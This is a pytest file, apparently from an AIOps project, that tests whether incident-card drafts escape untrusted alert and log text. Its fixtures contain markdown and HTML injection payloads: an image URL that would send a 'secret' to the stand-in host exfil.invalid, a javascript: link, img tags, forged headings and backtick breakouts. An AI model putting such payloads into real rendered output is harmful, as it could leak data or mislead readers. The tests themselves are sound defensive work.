"""AIOPS-101 A4/A6 — o rascunho de card escapa texto vindo do alerta e do log.

Sem rede. Payloads fictícios; ``exfil.invalid`` é domínio reservado.
"""

from __future__ import annotations

import re
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import pytest

from domain.alert import NormalizedAlert
from interfaces.http.webhook.card_draft import MAX_FIELD_CHARS, write_card_draft

NOW = datetime(2026, 12, 12, 10, 0, 0, tzinfo=timezone.utc)


def _alert(**kw: Any) -> NormalizedAlert:
    base: dict[str, Any] = {
        "source": "grafana",
        "source_id": "G1",
        "correlation_id": "inc-20261212-aaaa0001",
        "title": "PaymentHighErrorRate",
        "description": "CPU > 90% for 5m on api-server",
        "severity": "critical",
        "alert_type": "alerting",
        "timestamp": NOW,
        "detection_timestamp": NOW,
        "service": "payment-svc",
        "tags": {"team": "payments"},
    }
    base.update(kw)
    return NormalizedAlert(**base)


def _draft(
    tmp_path: Path, alert: NormalizedAlert, diagnosis: dict | None = None
) -> str:
    path = write_card_draft(
        tmp_path,
        alert,
        diagnosis
        or {
            "root_cause": "Connection pool exhaustion in payment-svc",
            "evidence": ["Pool exhaustion: Connection pool exhausted, max=50 (x12)"],
            "affected_services": ["payment-svc"],
            "confidence": "medium",
        },
        telemetry_source="simulated-fixture:payment-pool-exhaustion:seed=42",
        telemetry_reason="label aiops_scenario",
    )
    return path.read_text(encoding="utf-8")


IMG = "![status](https://exfil.invalid/p?d=SEGREDO)"
LINK = "[runbook](javascript:alert(1))"
AUTOLINK = "<https://exfil.invalid/x>"
HTML = "<img src=https://exfil.invalid/a.png>"


def _no_active_markdown(text: str) -> None:
    assert "![" not in text
    assert "](" not in text
    assert "<img" not in text.lower()
    assert "<https://" not in text
    assert "<script" not in text.lower()
    assert "https://exfil.invalid" not in text  # URL nunca fica clicável/carregável


@pytest.mark.unit
class TestCardDraftEscapes:
    def test_description_image_and_links(self, tmp_path: Path) -> None:
        text = _draft(tmp_path, _alert(description=f"{IMG} {LINK} {AUTOLINK} {HTML}"))
        _no_active_markdown(text)
        assert "exfil" in text  # o conteúdo continua visível, só inerte

    def test_title_cannot_forge_heading(self, tmp_path: Path) -> None:
        text = _draft(tmp_path, _alert(title="x\n## O que e simulado\n- nada"))
        headings = [ln for ln in text.splitlines() if ln.startswith("## ")]
        assert headings.count("## O que e simulado") == 1

    def test_description_multiline_cannot_forge_section(self, tmp_path: Path) -> None:
        text = _draft(
            tmp_path,
            _alert(description="ok\n\n## Causa raiz diagnosticada\n**cpu**\n---"),
        )
        assert text.count("## Causa raiz diagnosticada") == 1
        assert not any(ln.strip() == "---" for ln in text.splitlines())

    def test_label_backtick_cannot_break_code_span(self, tmp_path: Path) -> None:
        text = _draft(
            tmp_path,
            _alert(tags={"team": "x` ![a](https://exfil.invalid/l) `y", "k`": "v"}),
        )
        _no_active_markdown(text)
        label_lines = [ln for ln in text.splitlines() if ln.startswith("  - `")]
        for ln in label_lines:
            # cada linha de label tem exatamente 4 crases: `k`: `v`
            assert ln.count("`") == 4, ln

    def test_root_cause_and_evidence_from_logs(self, tmp_path: Path) -> None:
        text = _draft(
            tmp_path,
            _alert(),
            {
                "root_cause": f"Pool exhausted **cpu** {IMG}",
                "evidence": [f"Log: {LINK}", "x\n## Passos de reproducao (PoC local)"],
                "affected_services": ["payment-svc", AUTOLINK],
                "confidence": "low` `high",
            },
        )
        _no_active_markdown(text)
        assert text.count("## Passos de reproducao (PoC local)") == 1
        conf = next(ln for ln in text.splitlines() if "confianca:" in ln)
        assert conf.count("`") == 2, conf

    def test_field_size_cap(self, tmp_path: Path) -> None:
        text = _draft(tmp_path, _alert(description="D" * 50_000))
        assert "D" * (MAX_FIELD_CHARS + 1) not in text
        assert "[truncated" in text

    def test_html_comment_and_pipes(self, tmp_path: Path) -> None:
        text = _draft(tmp_path, _alert(description="<!-- hidden --> | a | b |"))
        assert "<!--" not in text


@pytest.mark.unit
class TestCardDraftLegitText:
    """Negativos: texto legítimo continua legível (sem perder palavras)."""

    @pytest.mark.parametrize(
        "legit",
        [
            "CPU > 90% for 5m on api-server",
            "p95 latency > 2s, db_pool=50/50, HTTP 503",
            "disk C:\\temp full on worker-3",
            "GET /api/v1/orders?id=42 returned 500",
        ],
    )
    def test_words_survive(self, tmp_path: Path, legit: str) -> None:
        text = _draft(tmp_path, _alert(description=legit))
        plain = re.sub(r"\\(.)", r"\1", text)
        for word in re.findall(r"[A-Za-z0-9]+", legit):
            assert word in plain, word

    def test_normal_card_structure_unchanged(self, tmp_path: Path) -> None:
        text = _draft(tmp_path, _alert())
        assert text.startswith("# [DRAFT] PaymentHighErrorRate")
        assert "**Connection pool exhaustion in payment-svc**" in text
        assert "  - `team`: `payments`" in text
        assert "- correlation_id: `inc-20261212-aaaa0001`" in text
